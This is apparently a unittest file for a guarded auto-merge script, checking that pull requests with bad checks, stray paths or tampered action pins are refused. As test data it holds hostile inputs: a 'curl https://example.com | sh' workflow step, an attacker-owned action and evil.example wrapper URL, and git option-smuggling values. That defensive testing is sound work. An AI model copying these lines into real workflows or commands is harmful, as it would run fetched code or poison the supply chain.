"""Tests for scripts/merge_ready.py (issue 136). Run: python3 -I scripts/test_merge_ready.py

The GitHub REST API is replaced by a fake; no test touches the network. Every negative case must leave the merge call
unmade (`FakeApi.merged` stays empty)."""

import ast
import base64
import contextlib
import copy
import importlib.util
import io
import itertools
import os
import py_compile
import re
import subprocess
import sys
import tempfile
import tomllib
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))
sys.path.insert(0, str(Path(__file__).resolve().parent / "hooks"))
import ci_jobs  # noqa: E402  # justified: must follow the sys.path insert above
import ci_scope  # noqa: E402  # justified: its SELFTESTS are the gate self-tests CI runs without naming them
import ci_jobs_fixture  # noqa: E402  # justified: must follow the sys.path insert above
import merge_ready  # noqa: E402  # justified: must follow the sys.path insert above
import repo_slug  # noqa: E402  # justified: must follow the sys.path insert above
import pretooluse_guard  # noqa: E402  # justified: its PROTECTED list is the source of the process files (R1-03)
import approve_facts  # noqa: E402  # justified: must follow the sys.path insert above
import trace_check  # noqa: E402  # justified: must follow the sys.path insert above
import test_approve_facts as approve_world  # noqa: E402  # justified: its passing low-risk PR ties the parser to the real output

ROOT = Path(__file__).resolve().parent.parent
SCRIPT = ROOT / "scripts" / "merge_ready.py"
REPO = "bondo/tally"  # fixtures only: main() takes the repository from scripts/repo_slug.py (M1-85), tests pass it in
SHA = "a" * 40
OTHER_SHA = "b" * 40
MB = "7" * 40  # the merge base of a fixture PR head and main (the commit its CI saw)
N = 77
REQUIRED = ["guards", "tasks", "static"]
PIN_OLD = "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1"
PIN_NEW = "      - uses: actions/checkout@" + "c" * 40 + " # v7.1.0"
SUB_OLD = "        uses: github/codeql-action/init@" + "d" * 40 + " # v4.1.0"
SUB_NEW = "        uses: github/codeql-action/init@" + "e" * 40 + " # v4.2.0"
WRAP_OLD = "distributionUrl=https\\://services.gradle.org/distributions/gradle-9.1-bin.zip"
WRAP_NEW = "distributionUrl=https\\://services.gradle.org/distributions/gradle-9.2-all.zip"
WRAP_PATCH = f"@@ -1,2 +1,2 @@\n-{WRAP_OLD}\n+{WRAP_NEW}\n-distributionSha256Sum={'1' * 64}\n+distributionSha256Sum={'2' * 64}"


PIN_TAGS = {("actions/checkout", "v7.1.0"): "c" * 40, ("github/codeql-action", "v4.2.0"): "e" * 40}


def fake_resolver(table=None, calls=None):
    """A stand-in for the tag lookup: (owner/repo, tag) -> the commit sha the tag points to; no network."""
    table = PIN_TAGS if table is None else table

    def resolve(repo, tag):
        if calls is not None:
            calls.append((repo, tag))
        if (repo, tag) not in table:
            raise merge_ready.PinError(f"tag {tag} not found in {repo}")
        return table[(repo, tag)]

    return resolve


DRAFT = "Status: working draft, 2026-11-21; not owner-approved (see issue #15)."


def doc_text(status=DRAFT, lines_before=0):
    return "# Title\n\n" + "filler\n" * lines_before + f"{status}\n\nBody.\n"


def with_contents(api, name, base=None, head=None):
    """Serve a file's text at the base (main and the merge base MB) and at the head (SHA), as the contents API does."""
    for ref, text in (("main", base), (MB, base), (SHA, head)):  # the merge base is main as the PR saw it, unless a test says main moved
        if text is not None:
            api.data[f"repos/{REPO}/contents/{name}?ref={ref}"] = {"content": base64.b64encode(text.encode()).decode()}
    return api


def file_entry(name, status="modified", patch="@@ -1 +1 @@\n-old\n+new", previous=None):
    entry = {"filename": name, "status": status, "patch": patch}
    if previous:
        entry["previous_filename"] = previous
    return entry


def run(name, status="completed", conclusion="success", rid=1, app=15368, slug="github-actions", output=None):
    out = {"title": None, "summary": None, "annotations_count": 0} if output is None else output
    return {"id": rid, "name": name, "status": status, "conclusion": conclusion, "app": {"id": app, "slug": slug}, "output": out}


class FakeApi:
    """Answers the few REST routes merge_ready uses, from a dict keyed by path (no query string)."""

    def __init__(self, data):
        self.data = data
        self.merged = []
        self.requested = []
        self.sent = []  # (method, path, fields) of every write other than the merge PUT: the follow-up closes and their comments

    def get(self, path):
        self.requested.append(path)
        if "/contents/app/src/main/res/" in path and path not in self.data:  # a res XML file at the head: harmless unless a test says otherwise
            return {"content": base64.b64encode(b"<resources><string name='a'>A</string></resources>").decode()}
        if f"repos/{REPO}/contents/docs/" in path and path not in self.data:  # a docs file: a working draft, unless a test says otherwise
            return {"content": base64.b64encode(doc_text().encode()).decode()}
        return copy.deepcopy(self.data[path])

    def pages(self, path, key=None):
        self.requested.append(path)
        return copy.deepcopy(self.data[path])

    def put(self, path, fields):
        self.merged.append((path, dict(fields)))
        return {"merged": True, "sha": "d" * 40}

    def send(self, method, path, fields):
        self.sent.append((method, path, dict(fields)))
        return {}


def slow_runs(*given):
    """A successful run of every slow job that `given` does not name (7956734919: merge_ready wants one for each)."""
    named = {c["name"] for c in given}
    return [run(name) for name in merge_ready.SLOW_JOBS if name not in named]


def make_api(
    files=None,
    title="Update the plan",
    body="Refreshes section 4. See issue 15.",
    sha=SHA,
    state="clean",
    checks=None,
    required=None,
    commits=None,
    base="main",
    counts=None,
    slow=True,
):
    files = files if files is not None else [file_entry("docs/product/flow.md")]
    commits = commits if commits is not None else [{"commit": {"message": "Edit flow doc"}}]
    counts = counts or {}
    pulls = f"repos/{REPO}/pulls/{N}"
    contexts = REQUIRED if required is None else required
    rules = [{"type": "required_status_checks", "parameters": {"required_status_checks": [{"context": c, "integration_id": 15368} for c in contexts]}}]
    return FakeApi(
        {
            **state_pages(labelled(CURRENT), closed_issue(PREVIOUS, 18)),
            pulls: {
                "head": {"sha": sha},
                "base": {"ref": base},
                "title": title,
                "body": body,
                "mergeable_state": state,
                "draft": False,
                "changed_files": counts.get("files", len(files)),
                "commits": counts.get("commits", len(commits)),
            },
            pulls + "/files": files,
            pulls + "/commits": commits,
            f"repos/{REPO}/rules/branches/{base}": rules,
            f"repos/{REPO}/commits/{SHA}/check-runs": (given := checks if checks is not None else [run(c) for c in REQUIRED]) + slow * slow_runs(*given),
            f"repos/{REPO}/compare/{base}...{sha}": {"merge_base_commit": {"sha": MB}},  # the merge-race check: main has not moved since the base
            f"repos/{REPO}/compare/{MB}...{base}": {"files": []},
        }
    )


def go(api, sha=SHA, kind="working-draft-docs", resolver=None, flags=(), **kwargs):
    out, err = io.StringIO(), io.StringIO()
    kwargs.setdefault("repo", REPO)
    if "sleep" not in kwargs and "clock" not in kwargs:  # no test really sleeps: a lone `unknown` is waited for without --wait too
        fake = FakeWait(api)
        kwargs.update(sleep=fake.sleep, clock=fake.clock)
    code = merge_ready.main([*flags, str(N), sha, kind], api=api, out=out, err=err, resolver=resolver or fake_resolver(), **kwargs)
    return code, out.getvalue() + err.getvalue()


PLAN_MD = "docs/PLAN.md"
PLAN = "# Plan\n\nfirst\n\nb\n\nc\n\nd\n\nlast\n"
STORIES = "# Stories\n\n## 1. Start\n\n**LIST-01 Story.**\n\n"
TASKS_BASE = (
    'milestones = ["M1"]\n\n# Order within a milestone = priority.\n[[task]]\nid = "M1-01"\ntitle = "A"\nstatus = "todo"\n'
    'assignee = "implementer"\nrisk_class = "B"\ndepends_on = []\nnotes = """\nfirst\nsecond\n"""\n\n'
    '[[task]]\nid = "M1-02"\ntitle = "C"\nstatus = "done"\nassignee = "implementer"\nrisk_class = "B"\n'
    'depends_on = []\n\n[[task]]\nid = "M1-O1"\ntitle = "B"\nstatus = "todo"\nassignee = "owner"\ndepends_on = []\n'
)
TASKS_DONE = TASKS_BASE.replace('id = "M1-01"\ntitle = "A"\nstatus = "todo"', 'id = "M1-01"\ntitle = "A"\nstatus = "done"').replace(
    'depends_on = []\n\n[[task]]\nid = "M1-O1"', 'depends_on = []\npr = 7\n\n[[task]]\nid = "M1-O1"'
)  # an agent task done, with its pr


REAL_GIT = merge_ready.GitMergeTree._git


def no_git_in_the_checkout(self, *args, **kwargs):
    """GitMergeTree._git for this module: a test gives it a repository of its own, outside the checkout. In the checkout its `git fetch` goes to the network and
    rewrites .git/FETCH_HEAD, which scripts/tasks.py reads while CI's `tasks` job runs both side by side (M2-224.3). Raises what merge_ready
    does not catch, so it is never read as a refusal."""
    if self.cwd is None or Path(self.cwd).resolve().is_relative_to(ROOT):
        raise AssertionError(f"a test runs git {args[0]} in the checkout: give it a docs_merge or merge_tree fake")
    return REAL_GIT(self, *args, **kwargs)


def setUpModule():
    patched = mock.patch.object(merge_ready.GitMergeTree, "_git", no_git_in_the_checkout)
    patched.start()
    unittest.addModuleCleanup(patched.stop)


class CheckoutGitGuardTests(unittest.TestCase):
    """trace: M2-224.3"""

    def test_git_in_the_checkout_fails_the_test(self):
        for cwd in (None, ROOT, ROOT / "scripts"):
            with self.subTest(cwd=cwd), self.assertRaisesRegex(AssertionError, "git fetch in the checkout"):
                merge_ready.GitMergeTree(N, cwd=cwd)._git("fetch", "--quiet", "origin")

    def test_git_in_a_repository_of_the_test_runs(self):
        with tempfile.TemporaryDirectory() as tmp:
            git = merge_ready.GitMergeTree(N, cwd=tmp)
            git._git("init", "--quiet")
            self.assertEqual(git._git("rev-parse", "--is-inside-work-tree").stdout.strip(), "true")


class HappyPathTests(unittest.TestCase):
    def test_docs_squash_merge_is_sha_pinned(self):
        api = make_api()
        code, text = go(api)
        self.assertEqual(code, 0, text)
        want = {"merge_method": "squash", "sha": SHA, "commit_title": "Update the plan (#77)", "commit_message": "Refreshes section 4. See issue 15."}
        self.assertEqual(api.merged, [(f"repos/{REPO}/pulls/{N}/merge", want)])

    def test_tasks_sync_with_only_tasks_toml(self):
        # R8-02: the content is checked, so the fixture serves a readable tasks.toml at the base and the head
        api = with_contents(make_api(files=[file_entry("docs/tasks.toml")]), "docs/tasks.toml", base=TASKS_BASE, head=TASKS_DONE)
        self.assertEqual(go(api, kind="tasks-sync")[0], 0)
        self.assertEqual(len(api.merged), 1)

    def test_dependabot_manifests_and_workflow_pin(self):
        patch = f"@@ -3 +3 @@\n-{PIN_OLD}\n+{PIN_NEW}"
        files = [
            file_entry("gradle/wrapper/gradle-wrapper.properties", patch=WRAP_PATCH),
            file_entry(".github/workflows/status.yml", patch=f"@@ -3 +3 @@\n-{SUB_OLD}\n+{SUB_NEW}"),
            file_entry(".github/workflows/ci.yml", patch=patch),
        ]
        api = make_api(files=files)
        self.assertEqual(go(api, kind="dependabot")[0], 0)
        self.assertEqual(len(api.merged), 1)

    def test_every_listed_working_draft_is_accepted(self):
        names = (
            "docs/PLAN.md",
            "docs/product/stories.md",
            "docs/product/flow.md",
            "docs/product/rubric.md",
            "design/tokens.json",
            "docs/milestones/M1.md",
            "docs/product/wireframes/wireframes.html",
            "docs/product/wireframes/01-sign-in-dark.png",
        )
        files = [file_entry(n) for n in names[:-1]] + [{"filename": names[-1], "status": "added"}]  # a png has no patch
        self.assertEqual(go(make_api(files=files))[0], 0)

    def test_extra_runs_do_not_matter_and_the_latest_run_of_a_check_counts(self):
        old_red = run("guards", conclusion="failure", rid=1)
        for extra in ([run("optional", conclusion="failure")], [old_red]):  # not required; and older than the green run below
            self.assertEqual(go(make_api(checks=[run("guards", rid=2), run("tasks"), run("static"), *extra]))[0], 0)


class RefusalTests(unittest.TestCase):
    def refused(self, api, reason, sha=SHA, kind="working-draft-docs", resolver=None):
        code, text = go(api, sha=sha, kind=kind, resolver=resolver)
        self.assertNotEqual(code, 0, text)
        self.assertEqual(api.merged, [], "a refused PR must not be merged")
        self.assertRegex(text, reason)

    def test_head_moved_from_the_given_sha(self):
        self.refused(make_api(sha=OTHER_SHA), r"head .*" + OTHER_SHA[:7] + r".*not .*" + SHA[:7])

    def test_behind_blocked_dirty_and_unknown_are_not_clean(self):
        for state in ("behind", "blocked", "dirty", "unknown", "unstable", "draft", "has_hooks"):
            with self.subTest(state=state):
                self.refused(make_api(state=state), rf"mergeable_state.*{state}")

    def test_required_check_red_pending_or_missing(self):
        pending = run("static", status="in_progress", conclusion=None)
        cases = [
            ([run("guards"), run("tasks", conclusion="failure"), run("static")], r"tasks.*failure"),
            ([run("guards"), run("tasks"), pending], r"static.*(pending|in_progress)"),
            ([run("guards"), run("tasks")], r"static.*(missing|no check run)"),
        ]
        for conclusion in ("skipped", "neutral", "cancelled", "timed_out", "action_required"):  # none of these is success
            cases.append(([run("guards"), run("tasks", conclusion=conclusion), run("static")], rf"tasks.*{conclusion}"))
        cases += [([run("tasks"), run("static")], r"guards.*missing"), ([run("guards", conclusion="skipped"), run("tasks"), run("static")], r"guards.*skipped")]
        for checks, reason in cases:
            with self.subTest(reason=reason):
                self.refused(make_api(checks=checks), reason)

    def test_no_required_checks_configured_fails_closed(self):
        self.refused(make_api(required=[]), r"required (status )?checks")

    def test_closing_keywords_are_allowed(self):  # owner decision 7695898772 item 1 on #910: GitHub's auto-close is off, so the rule is gone
        cases = [{"body": t} for t in ("Fixes #12", "closes #12", "This will resolve #12.", "Closed: #12", "fix owner/repo#12", "RESOLVED #12")]
        cases += [{"title": "Fix #12 in the plan"}, {"commits": [{"commit": {"message": "Edit flow doc\n\nCloses #12"}}]}]
        for kwargs in cases:
            with self.subTest(**kwargs):
                self.assertEqual(go(make_api(**kwargs))[0], 0)

    def test_path_outside_docs_kind(self):
        owner_only = ("docs/product/naming.md", "docs/reviews/README.md", "docs/reviews/collaborator-workflow.md", "docs/reviews/new.md")  # R3-01
        for name in ("scripts/merge_ready.py", "docs/tasks.toml", "docs/ORCHESTRATION.md", "CLAUDE.md", ".github/workflows/ci.yml", *owner_only):
            with self.subTest(name=name):
                files = [file_entry("docs/product/flow.md"), file_entry(name)]
                self.refused(make_api(files=files), re.escape(name))

    def test_tasks_sync_refuses_any_other_file(self):
        files = [file_entry("docs/tasks.toml"), file_entry("docs/product/flow.md")]
        self.refused(make_api(files=files), r"docs/product/flow\.md", kind="tasks-sync")

    def test_dotdot_path_and_rename_out_of_the_allowed_paths_are_refused(self):
        for entry, reason in (
            (file_entry("docs/product/../../scripts/x.py"), r"\.\."),
            (file_entry("docs/product/new.md", status="renamed", previous="scripts/guards.sh"), r"scripts/guards\.sh"),
        ):
            with self.subTest(reason=reason):
                self.refused(make_api(files=[entry]), reason)

    def test_dependabot_workflow_without_a_patch_is_refused(self):
        files = [file_entry(".github/workflows/ci.yml")]
        del files[0]["patch"]
        self.refused(make_api(files=files), r"ci\.yml.*patch", kind="dependabot")

    def test_docs_kind_refuses_workflow_pin_changes(self):
        patch = f"@@ -3 +3 @@\n-{PIN_OLD}\n+{PIN_NEW}"
        self.refused(make_api(files=[file_entry(".github/workflows/ci.yml", patch=patch)]), r"ci\.yml")

    def test_queued_rerun_beats_an_older_green_run(self):
        queued = run("guards", status="queued", conclusion=None, rid=9)
        self.refused(make_api(checks=[queued, run("guards", rid=2), run("tasks"), run("static")]), r"guards.*pending")

    def test_success_from_another_app_does_not_count(self):
        self.refused(make_api(checks=[run("guards", app=999), run("tasks"), run("static")]), r"guards.*missing")

    def test_base_other_than_main_is_refused(self):
        self.refused(make_api(base="release"), r"base .*release.*main")

    def test_truncated_file_or_commit_list_is_refused(self):
        for counts, reason in (({"files": 3001}, r"files.*3001"), ({"commits": 251}, r"commits.*251")):
            with self.subTest(counts=counts):
                self.refused(make_api(counts=counts), reason)

    def test_dependabot_workflow_changes_beyond_a_repin_are_refused(self):
        evil, other = PIN_NEW.replace("actions/checkout", "attacker/checkout"), SUB_NEW.replace("/init@", "/analyze@")
        patches = [
            f"@@ -3 +3 @@\n-{PIN_OLD}\n+{evil}",
            f"@@ -3 +3 @@\n-{SUB_OLD}\n+{other}",  # another action or sub-path
            f"@@ -3,2 +3,3 @@\n-{PIN_OLD}\n+{PIN_NEW}\n+      - run: curl https://example.com | sh",  # an extra line
            f"@@ -3 +3 @@\n-{PIN_OLD}\n+      - uses: actions/checkout@v7",  # a tag, not a sha
            f"@@ -3 +3,2 @@\n {PIN_OLD}\n+{PIN_NEW}",
            f"@@ -3,2 +3 @@\n {PIN_NEW}\n-{PIN_OLD}",  # an added or a removed step
            f"@@ -3,3 +3,3 @@\n-{PIN_OLD}\n     with: {{}}\n+{PIN_NEW}",
        ]  # R2-02: a pin moved across context lines
        for patch in patches:
            with self.subTest(patch=patch):
                files = [file_entry(".github/workflows/ci.yml", patch=patch)]
                self.refused(make_api(files=files), r"ci\.yml.*(pin|uses)", kind="dependabot")

    def test_status_line_edit_that_keeps_not_owner_approved_is_fine(self):
        tail = "; not owner-approved (see issue #15)."
        keep = f"@@ -3 +3 @@\n-Status: working draft, 2026-11-15{tail}\n+Status: working draft, 2026-11-18{tail}"
        self.assertEqual(go(make_api(files=[file_entry("docs/product/stories.md", patch=keep)]))[0], 0)

    def test_sign_off_that_removes_not_owner_approved_is_refused(self):
        """R3-01: turning a working draft into an approved doc is the owner's call, whatever the file."""
        flip = "@@ -3 +3 @@\n-Status: working draft, merged as the baseline; not owner-approved (see issue #15).\n+Status: approved by the owner, 2026-11-18."
        no_patch = [
            {"filename": "docs/product/stories.md", "status": "modified"},
            {"filename": "docs/PLAN.md", "status": "removed"},
            {"filename": "docs/product/wireframes/p.png", "status": "renamed", "previous_filename": "docs/PLAN.md"},
        ]  # R4-01
        for f in [file_entry(n, patch=flip) for n in ("docs/product/stories.md", "docs/PLAN.md", "design/tokens.json")] + no_patch:
            with self.subTest(f=f):
                self.refused(make_api(files=[f]), re.escape(f["filename"]) + r".*not owner-approved")

    def test_dependabot_renamed_or_deleted_file_is_refused(self):
        """R3-02: a dependency bump only modifies files."""
        for status in ("renamed", "removed", "added"):
            with self.subTest(status=status):
                files = [file_entry("gradle/wrapper/gradle-wrapper.jar", status=status)]
                self.refused(make_api(files=files), rf"gradle-wrapper\.jar.*{status}", kind="dependabot")

    def test_dependabot_manifests_go_to_the_owner(self):
        """R2-01: manifests whose content is not checked (a `test` script, postinstall, a requirement URL) are outside the kind."""
        for name in (
            "firebase/package.json",
            "firebase/package-lock.json",
            "gradle/libs.versions.toml",
            "scripts/requirements-lint.txt",
            "app/build.gradle.kts",
        ):
            with self.subTest(name=name):
                self.refused(make_api(files=[file_entry(name)]), rf"outside kind dependabot: {re.escape(name)}", kind="dependabot")

    def test_dependabot_wrapper_other_host_or_property_is_refused(self):
        evil = "distributionUrl=https\\://evil.example/gradle-9.2-bin.zip"
        for patch in (f"@@ -1 +1 @@\n-{WRAP_OLD}\n+{evil}", "@@ -1 +1 @@\n-networkTimeout=10000\n+networkTimeout=1"):
            with self.subTest(patch=patch):
                files = [file_entry("gradle/wrapper/gradle-wrapper.properties", patch=patch)]
                self.refused(make_api(files=files), r"gradle-wrapper\.properties", kind="dependabot")

    def test_no_changed_files_is_refused(self):
        self.refused(make_api(files=[]), r"no changed files")

    def test_all_failures_are_listed(self):
        api = make_api(state="behind", files=[file_entry("CLAUDE.md")])
        code, text = go(api)
        self.assertNotEqual(code, 0)
        for reason in ("behind", "CLAUDE.md"):
            self.assertIn(reason, text)
        self.assertEqual(api.merged, [])


def pin_files(old=PIN_OLD, new=PIN_NEW, name=".github/workflows/ci.yml"):
    return [file_entry(name, patch=f"@@ -3 +3 @@\n-{old}\n+{new}")]


class PinTagTests(unittest.TestCase):
    """R2-06: a re-pinned action must point at the commit its `# <tag>` comment names (an imposter commit is refused)."""

    def refused(self, files, reason, resolver=None):
        api = make_api(files=files)
        code, text = go(api, kind="dependabot", resolver=resolver)
        self.assertEqual(code, 1, text)
        self.assertRegex(text, reason)
        self.assertEqual(api.merged, [], "a refused PR must not be merged")

    def test_sha_equal_to_the_tag_commit_is_merged(self):
        calls = []
        api = make_api(files=pin_files())
        self.assertEqual(go(api, kind="dependabot", resolver=fake_resolver(calls=calls))[0], 0)
        self.assertEqual(calls, [("actions/checkout", "v7.1.0")])
        self.assertEqual(len(api.merged), 1)

    def test_every_new_pin_is_checked_including_sub_path_actions(self):
        calls = []
        files = pin_files() + pin_files(SUB_OLD, SUB_NEW, ".github/workflows/status.yml")
        self.assertEqual(go(make_api(files=files), kind="dependabot", resolver=fake_resolver(calls=calls))[0], 0)
        self.assertEqual(sorted(calls), [("actions/checkout", "v7.1.0"), ("github/codeql-action", "v4.2.0")])  # owner/repo, not owner/repo/init

    def test_one_bad_pin_among_good_ones_refuses_the_pr(self):
        files = pin_files() + pin_files(SUB_OLD, SUB_NEW, ".github/workflows/status.yml")
        table = {**PIN_TAGS, ("github/codeql-action", "v4.2.0"): "f" * 40}
        self.refused(files, r"status\.yml.*codeql-action.*v4\.2\.0", fake_resolver(table))

    def test_sha_of_a_different_commit_is_refused(self):
        table = {("actions/checkout", "v7.1.0"): "9" * 40}
        self.refused(pin_files(), r"ci\.yml.*actions/checkout.*v7\.1\.0.*" + "9" * 7 + ".*" + "c" * 7, fake_resolver(table))

    def test_missing_or_empty_tag_comment_is_refused(self):
        for new in (
            "      - uses: actions/checkout@" + "c" * 40,
            "      - uses: actions/checkout@" + "c" * 40 + " #",
            "      - uses: actions/checkout@" + "c" * 40 + "   # ",
        ):
            with self.subTest(new=new):
                calls = []
                self.refused(pin_files(new=new), r"ci\.yml.*actions/checkout.*tag comment", fake_resolver(calls=calls))
                self.assertEqual(calls, [], "nothing to look up without a tag")

    def test_unknown_tag_is_refused(self):
        self.refused(pin_files(new=PIN_NEW.replace("v7.1.0", "v9.9.9")), r"v9\.9\.9.*not found", fake_resolver())

    def test_lookup_failure_fails_closed(self):
        def broken(repo, tag):
            raise merge_ready.PinError(f"git ls-remote {repo} failed: network unreachable")

        self.refused(pin_files(), r"ci\.yml.*actions/checkout.*network unreachable", broken)

    def test_unexpected_resolver_crash_is_refused_with_a_reason(self):
        """R1-01: a crash in the lookup gives a clean exit 1 and a reason, not a traceback (and never a merge)."""

        def crash(repo, tag):
            raise OSError("boom")

        self.refused(pin_files(), r"ci\.yml.*actions/checkout.*v7\.1\.0.*lookup crashed \(OSError\)", crash)

    def test_a_pin_that_pin_only_accepts_but_cannot_be_parsed_is_refused(self):
        """R1-02: every line pin_only accepts must get the tag check; a line the tag check cannot read fails closed."""
        old, new = "      - uses: actions/checkout/@" + "a" * 40 + " # v1.0.0", "      - uses: actions/checkout/@" + "b" * 40 + " # v9.9.9"
        self.assertTrue(merge_ready.pin_only(f"@@ -3 +3 @@\n-{old}\n+{new}"), "precondition: pin_only accepts this diff")
        calls = []
        self.refused(pin_files(old, new), r"ci\.yml.*unparsed pin", fake_resolver(calls=calls))
        self.assertEqual(calls, [])

    def test_a_pin_change_with_extra_edits_is_still_refused_even_when_the_sha_is_right(self):
        patch = f"@@ -3,2 +3,3 @@\n-{PIN_OLD}\n+{PIN_NEW}\n+      - run: curl https://example.com | sh"
        self.refused([file_entry(".github/workflows/ci.yml", patch=patch)], r"ci\.yml.*(pin|uses)", fake_resolver())

    def test_wrapper_bump_makes_no_lookup(self):
        calls = []
        files = [file_entry("gradle/wrapper/gradle-wrapper.properties", patch=WRAP_PATCH)]
        self.assertEqual(go(make_api(files=files), kind="dependabot", resolver=fake_resolver(calls=calls))[0], 0)
        self.assertEqual(calls, [])

    def test_docs_kind_makes_no_lookup(self):
        calls = []
        self.assertEqual(go(make_api(), resolver=fake_resolver(calls=calls))[0], 0)
        self.assertEqual(calls, [])


class FakeRun:
    """Replaces subprocess.run for ls_remote_resolver: records the command, answers with a canned result."""

    def __init__(self, stdout="", returncode=0, stderr="", exc=None):
        self.result = subprocess.CompletedProcess([], returncode, stdout, stderr)
        self.exc = exc
        self.cmds = []

    def __call__(self, cmd, **kwargs):
        self.cmds.append((cmd, kwargs))
        if self.exc:
            raise self.exc
        return self.result


class LsRemoteResolverTests(unittest.TestCase):
    TAG_OBJ, COMMIT = "1" * 40, "2" * 40

    def resolve(self, runner, repo="actions/checkout", tag="v7.1.0"):
        return merge_ready.ls_remote_resolver(runner)(repo, tag)

    def test_asks_git_ls_remote_for_the_tag_and_its_peeled_commit(self):
        runner = FakeRun(f"{self.COMMIT}\trefs/tags/v7.1.0\n")
        self.assertEqual(self.resolve(runner), self.COMMIT)
        cmd, kwargs = runner.cmds[0]
        self.assertEqual(cmd, ["git", "ls-remote", "https://github.com/actions/checkout", "refs/tags/v7.1.0", "refs/tags/v7.1.0^{}"])
        self.assertTrue(kwargs.get("timeout"), "a hung network must not hang the merge agent")

    def test_annotated_tag_is_dereferenced_to_its_commit(self):
        for lines in (
            (f"{self.TAG_OBJ}\trefs/tags/v7.1.0", f"{self.COMMIT}\trefs/tags/v7.1.0^{{}}"),  # either output order
            (f"{self.COMMIT}\trefs/tags/v7.1.0^{{}}", f"{self.TAG_OBJ}\trefs/tags/v7.1.0"),
        ):
            with self.subTest(lines=lines):
                self.assertEqual(self.resolve(FakeRun("\n".join(lines) + "\n")), self.COMMIT)

    def test_other_refs_in_the_output_are_ignored(self):
        out = f"{'3' * 40}\trefs/tags/v7.1.0-rc1\n{self.COMMIT}\trefs/tags/v7.1.0\n"
        self.assertEqual(self.resolve(FakeRun(out)), self.COMMIT)

    def test_failures_all_raise_pin_error(self):
        cases = {
            "ls-remote error": FakeRun(returncode=128, stderr="fatal: unable to access"),
            "no such tag": FakeRun(""),
            "no matching ref": FakeRun(f"{'3' * 40}\trefs/tags/other\n"),
            "garbled sha": FakeRun("zzzz\trefs/tags/v7.1.0\n"),
            "timeout": FakeRun(exc=subprocess.TimeoutExpired("git", 30)),
            "no git": FakeRun(exc=FileNotFoundError("git")),
        }
        for name, runner in cases.items():
            with self.subTest(name), self.assertRaises(merge_ready.PinError):
                self.resolve(runner)

    def test_a_repo_or_tag_that_could_smuggle_an_option_or_a_url_is_refused_before_git_runs(self):
        for repo, tag in (
            ("actions/checkout", "--upload-pack=evil"),
            ("actions/checkout", "v1 refs/heads/main"),
            ("-o/evil", "v1"),
            ("actions/checkout/../x", "v1"),
            ("evil.example/x@y", "v1"),
            ("actions", "v1"),
        ):
            with self.subTest(repo=repo, tag=tag):
                runner = FakeRun(f"{self.COMMIT}\trefs/tags/v1\n")
                with self.assertRaises(merge_ready.PinError):
                    self.resolve(runner, repo, tag)
                self.assertEqual(runner.cmds, [])


class SlowJobTests(unittest.TestCase):
    """7956734919 (M2-165): the slow jobs are skipped on a draft, and a skipped job is no pass at the merge, ruleset or not."""

    def checks(self, *ui):
        return [*(run(c) for c in REQUIRED), *slow_runs(run("ui")), *ui]

    def refused(self, checks, reason, required=None):
        api = make_api(checks=checks, required=required, slow=False)
        code, text = go(api)
        self.assertEqual((code, api.merged), (1, []), text)
        self.assertRegex(text, reason)

    def test_a_slow_job_that_did_not_succeed_on_the_head_refuses(self):
        cases = {
            "skipped on the draft and never run again": ((run("ui", conclusion="skipped"),), r"required check ui: skipped"),
            "still queued after ready": ((run("ui", conclusion="skipped"), run("ui", status="queued", conclusion=None, rid=2)), r"ui: pending"),
            "success, then skipped": ((run("ui"), run("ui", conclusion="skipped", rid=2)), r"ui: skipped"),
            "failed": ((run("ui", conclusion="failure"),), r"ui: failure"),
            "no run at all": ((), r"required check ui: missing"),
            "an unknown name is not the job": ((run("ui-api35"),), r"required check ui: missing"),
            "another app's success": ((run("ui", app=999),), r"required check ui: missing"),
        }
        for name, (ui, reason) in cases.items():
            for required in (None, [*REQUIRED, "ui"]):  # in the ruleset or not
                with self.subTest(name, required=required):
                    self.refused(self.checks(*ui), reason, required)

    def test_every_slow_job_is_checked(self):
        for name in merge_ready.SLOW_JOBS:
            with self.subTest(name):
                self.refused([*(run(c) for c in REQUIRED), *slow_runs(run(name)), run(name, conclusion="skipped")], rf"{name}: skipped")

    def test_skipped_on_the_draft_then_a_later_success_merges(self):
        api = make_api(checks=self.checks(run("ui", conclusion="skipped"), run("ui", rid=2)), slow=False)
        self.assertEqual(go(api)[0], 0)

    def test_a_skip_inside_a_job_is_still_a_success(self):  # scripts/ci_scope.py skips steps, the job reports success
        self.assertEqual(go(make_api(checks=[*(run(c) for c in REQUIRED), run("analyze (java-kotlin)", conclusion="skipped")]))[0], 0)

    def test_slow_unrun_names_the_jobs_that_are_missing_or_whose_latest_run_was_skipped(self):
        runs = [
            run("ui", conclusion="skipped"),
            run("pit", conclusion="skipped"),
            run("pit", rid=2),
            run("static", conclusion="skipped"),
            run("firebase", app=999, slug="other"),
            run("screenshots", status="queued", conclusion=None),
        ]
        self.assertEqual(merge_ready.slow_unrun(runs), ["firebase", "release-smoke", "ui"])

    def test_a_skip_replaces_an_earlier_run_of_a_slow_job_only(self):  # R1-04: startup.yml adds a skipped run on every unrelated label
        cases = (
            ("a failure stays", "startup", [("failure", 10), ("skipped", 20)], [10]),
            ("a running one stays, whatever the order", "startup", [("skipped", 20), (None, 10)], [10]),
            ("the latest of several stays", "startup", [("failure", 10), ("success", 15), ("skipped", 20)], [15]),
            ("skips only: the latest", "startup", [("skipped", 10), ("skipped", 20)], [20]),
            ("a later run replaces a skip", "startup", [("skipped", 10), ("failure", 20)], [20]),
            ("a slow job's skip counts", "ui", [("success", 10), ("skipped", 20)], [20]),
        )
        for label, name, runs, want in cases:
            with self.subTest(label):
                self.assertEqual([r["id"] for r in merge_ready.latest_runs([run(name, conclusion=c, rid=i) for c, i in runs])], want)


class UsageTests(unittest.TestCase):
    def cli(self, *args):
        return subprocess.run([sys.executable, "-I", str(SCRIPT), *args], capture_output=True, text=True, timeout=30)

    def test_unknown_kind_exits_nonzero_before_any_api_call(self):
        api = make_api()
        code, text = go(api, kind="feature-code")
        self.assertNotEqual(code, 0)
        self.assertIn("unknown kind", text)
        self.assertEqual(api.requested, [])
        self.assertEqual(api.merged, [])

    def test_kinds_are_exactly_the_authorized_ones(self):
        self.assertEqual(sorted(merge_ready.KINDS), ["dependabot", "general", "owner-batch", "tasks-sync", "working-draft-docs"])

    def test_cli_unknown_kind(self):
        res = self.cli("12", SHA, "everything")
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("unknown kind", res.stderr + res.stdout)

    def test_cli_bad_arguments(self):
        for args in (
            ("x", SHA, "dependabot"),
            ("12", "abc", "dependabot"),
